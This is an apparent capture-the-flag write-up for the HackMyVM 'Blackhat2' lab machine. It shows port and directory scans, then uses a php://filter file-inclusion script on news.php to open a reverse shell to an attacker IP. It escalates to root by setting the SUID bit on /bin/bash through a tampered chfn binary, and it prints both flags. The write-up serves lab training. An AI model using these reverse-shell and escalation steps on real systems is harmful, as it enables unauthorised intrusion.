---
date: 2025-04-08T22:17:54+08:00
title : 'HackMyVM-Blackhat2'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -p- 192.168.31.221 -o nmapscan/ports
Starting Nmap 7.95 ( https://nmap.org ) at 2025-04-08 10:19 EDT
Nmap scan report for blackhat2 (192.168.31.221)
Host is up (0.0035s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
MAC Address: 08:00:27:44:B3:76 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)

$ gobuster dir -u http://192.168.31.221/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt --random-agent -b 401,403,404,500 -x php,html,zip
/news.php             (Status: 200) [Size: 3418]
/index.php            (Status: 200) [Size: 996]
/index.html           (Status: 200) [Size: 996]
/2021                 (Status: 200) [Size: 31875]
/2022                 (Status: 200) [Size: 34213]
/2023                 (Status: 200) [Size: 36067]
```

![截图 1](assets/001.png)

![截图 2](assets/002.png)

支持 php://filter 伪协议

![截图 3](assets/003.png)

```text
$ python php-filter-reverse.py -r 192.168.31.187 1234 'http://192.168.31.221/news.php?year='

(remote) www-data@blackhat2.hmv:/var/www/html$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

(remote) www-data@blackhat2.hmv:/var/www/html$ dpkg --verify
missing   c /etc/apache2/sites-available/000-default.conf
missing   c /etc/apache2/sites-available/default-ssl.conf
??5?????? c /etc/grub.d/10_linux
??5??????   /usr/bin/chfn
```

![截图 4](assets/004.png)

```text
(remote) www-data@blackhat2.hmv:/tmp$ cat /tmp/system
chmod +s /bin/bash
(remote) www-data@blackhat2.hmv:/tmp$ chmod +x system

(remote) www-data@blackhat2.hmv:/tmp$ ls -la /bin/bash
-rwsr-sr-x 1 root root 1265648 Apr 23  2023 /bin/bash

(remote) root@blackhat2.hmv:/root# id
uid=33(www-data) gid=33(www-data) euid=0(root) egid=0(root) groups=0(root),33(www-data)

(remote) root@blackhat2.hmv:/root# cat root.txt
30f55e2f86961a07e3a181a82f602ed6

(remote) root@blackhat2.hmv:/home/sml# cat user.txt
156532dab679edf6f8e53c8787a09264
```
